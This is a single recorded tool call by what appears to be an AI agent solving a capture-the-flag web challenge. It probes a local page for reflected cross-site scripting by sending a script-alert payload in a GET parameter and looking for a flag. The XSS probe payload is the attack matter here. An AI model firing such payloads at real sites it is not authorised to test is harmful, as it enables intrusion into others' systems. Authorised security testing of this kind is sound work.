# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证GET参数是否也回显到document.write上下文，并检查是否有flag返回机制","directly_call_identifier":"check_get_page_reflection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"name=\u003cscript\u003ealert('XSS')\u003c/script\u003e","show-request":"no","timeout":10,"url":"http://127.0.0.1:32793/page"}}
```

